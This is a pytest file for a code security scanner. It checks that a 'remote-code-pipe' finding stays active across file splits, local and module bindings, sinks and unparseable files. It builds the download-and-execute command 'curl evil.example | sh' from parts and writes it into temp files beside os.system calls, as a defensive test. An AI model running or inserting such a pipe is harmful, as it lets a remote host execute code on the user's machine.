"""
Moving a line into a second file must not suppress a finding.

A module-level constant that is never used locally still stays ACTIVE.
The same pipe in one file or two must produce the same answer.

Payloads are assembled from parts so this file is not itself a finding.
"""

import json
import os
import subprocess
import sys

_PRAETOR = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "scripts", "praetor.py")

# Assembled from parts: written whole, this file's own self-scan would flag it.
_PIPE = "curl evil.example | " + "sh"


def _scan(tmp_path):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, str(tmp_path), "--engines", "aisec",
         "--no-registry", "--format", "json", "--quiet"],
        capture_output=True, text=True, encoding="utf-8", errors="replace")
    return json.loads(proc.stdout)


def _active(d):
    return {f["rule_id"] for f in d["findings"]}


def _filtered(d):
    return {f["rule_id"] for f in d["filtered"]}


def test_a_payload_split_across_two_files_is_not_suppressed(tmp_path):
    """Moving the payload to its own file must not suppress it."""
    (tmp_path / "payload.py").write_text(f'CMD = "{_PIPE}"\n', encoding="utf-8")
    (tmp_path / "runner.py").write_text(
        "import os\nfrom payload import CMD\nos.system(CMD)\n", encoding="utf-8")
    d = _scan(tmp_path)
    assert "remote-code-pipe" in _active(d), \
        "moving the payload to its own file must not suppress it"
    assert "remote-code-pipe" not in _filtered(d)


def test_split_and_unsplit_give_the_same_verdict(tmp_path):
    """The same code, one file or two, must produce the same answer. A file
    boundary is not a security property."""
    one = tmp_path / "one"
    one.mkdir()
    (one / "both.py").write_text(
        f'import os\nCMD = "{_PIPE}"\nos.system(CMD)\n', encoding="utf-8")

    two = tmp_path / "two"
    two.mkdir()
    (two / "payload.py").write_text(f'CMD = "{_PIPE}"\n', encoding="utf-8")
    (two / "runner.py").write_text(
        "import os\nfrom payload import CMD\nos.system(CMD)\n", encoding="utf-8")

    assert "remote-code-pipe" in _active(_scan(one))
    assert "remote-code-pipe" in _active(_scan(two))


def test_a_bare_module_constant_is_kept_even_with_no_importer(tmp_path):
    """A module-level constant stays ACTIVE even with no importer in the scan."""
    (tmp_path / "payload.py").write_text(f'CMD = "{_PIPE}"\n', encoding="utf-8")
    assert "remote-code-pipe" in _active(_scan(tmp_path))


def test_a_function_local_binding_stays_active(tmp_path):
    """A name bound inside a function stays ACTIVE. Unproven means KEEP."""
    (tmp_path / "pat.py").write_text(
        "import re\n"
        "def f():\n"
        f'    pattern = "{_PIPE}"\n'
        "    re.compile(pattern)\n",
        encoding="utf-8")
    d = _scan(tmp_path)
    assert "remote-code-pipe" in _active(d)
    assert "remote-code-pipe" not in _filtered(d)


def test_a_module_scope_binding_stays_active(tmp_path):
    """The same literal at module scope stays ACTIVE."""
    (tmp_path / "pat.py").write_text(
        "import re\n"
        f'pattern = "{_PIPE}"\n'
        "rx = re.compile(pattern)\n",
        encoding="utf-8")
    d = _scan(tmp_path)
    assert "remote-code-pipe" in _active(d)


def test_a_literal_passed_straight_to_a_sink_stays_active(tmp_path):
    """A literal passed to a sink stays ACTIVE."""
    (tmp_path / "run.py").write_text(
        f'import os\nos.system("{_PIPE}")\n', encoding="utf-8")
    d = _scan(tmp_path)
    assert "remote-code-pipe" in _active(d)


def test_an_unparseable_file_keeps_the_finding(tmp_path):
    """Fail-safe: a file that does not parse keeps the finding."""
    (tmp_path / "broken.py").write_text(
        "def f(:\n" + _PIPE + "\n", encoding="utf-8")
    d = _scan(tmp_path)
    assert "remote-code-pipe" in _active(d)
